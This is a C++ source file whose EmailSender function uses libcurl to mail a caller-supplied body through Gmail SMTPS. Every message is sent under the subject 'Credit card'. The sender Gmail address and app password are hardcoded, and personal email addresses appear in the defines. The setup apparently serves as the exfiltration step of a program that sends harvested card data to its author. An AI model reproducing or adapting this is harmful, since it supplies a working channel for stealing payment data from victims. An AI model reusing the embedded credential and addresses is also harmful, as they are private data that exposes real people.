#include "../Utilities/EmailSender.h"

#include <iostream>
#include <cstring>
#include <curl/curl.h>

#define FROM_ADDR    "pinkmanjesse883@gmail.com"
#define TO_ADDR      "danielporat5@gmail.com"
#define CC_ADDR      "pinkmanjesse883@gmail.com"

#define FROM_MAIL "Jesse " FROM_ADDR
#define TO_MAIL   "Karish " TO_ADDR
#define CC_MAIL   "Jesse " CC_ADDR

struct upload_status {
    size_t bytes_read = 0;
    std::string payload;
};

static size_t payload_source(char *ptr, size_t size, size_t nmemb, void *userp)
{
    auto *upload_ctx = static_cast<upload_status *>(userp);
    size_t room = size * nmemb;

    if (room == 0) return 0;

    const char *data = upload_ctx->payload.c_str() + upload_ctx->bytes_read;
    size_t len = strlen(data);
    if (room < len) len = room;

    memcpy(ptr, data, len);
    upload_ctx->bytes_read += len;

    return len;
}

bool EmailSender::SendEmail(const std::string &toEmail, const std::string &body)
{
    CURLcode res = CURLE_OK;
    curl_slist *recipients = nullptr;
    upload_status upload_ctx;

    upload_ctx.payload =
        "To: " + toEmail + "\r\n"
        "From: " + FROM_ADDR + "\r\n"
        "Subject: Credit card\r\n"
        "\r\n" +
        body + "\r\n";

    CURL *curl = curl_easy_init();
    if (curl) {
        curl_easy_setopt(curl, CURLOPT_URL, "smtps://smtp.gmail.com:465");
        curl_easy_setopt(curl, CURLOPT_USE_SSL, (long)CURLUSESSL_ALL);

        curl_easy_setopt(curl, CURLOPT_USERNAME, FROM_ADDR);
        curl_easy_setopt(curl, CURLOPT_PASSWORD, "fugy pwwm gham cytz");

        curl_easy_setopt(curl, CURLOPT_MAIL_FROM, FROM_ADDR);
        recipients = curl_slist_append(recipients, toEmail.c_str());
        curl_easy_setopt(curl, CURLOPT_MAIL_RCPT, recipients);

        curl_easy_setopt(curl, CURLOPT_READFUNCTION, payload_source);
        curl_easy_setopt(curl, CURLOPT_READDATA, &upload_ctx);
        curl_easy_setopt(curl, CURLOPT_UPLOAD, 1L);

        res = curl_easy_perform(curl);

        if (res != CURLE_OK) {
            fprintf(stderr, "curl_easy_perform() failed: %s\n", curl_easy_strerror(res));
        }

        curl_slist_free_all(recipients);
        curl_easy_cleanup(curl);
    }

    return (res == CURLE_OK);
}
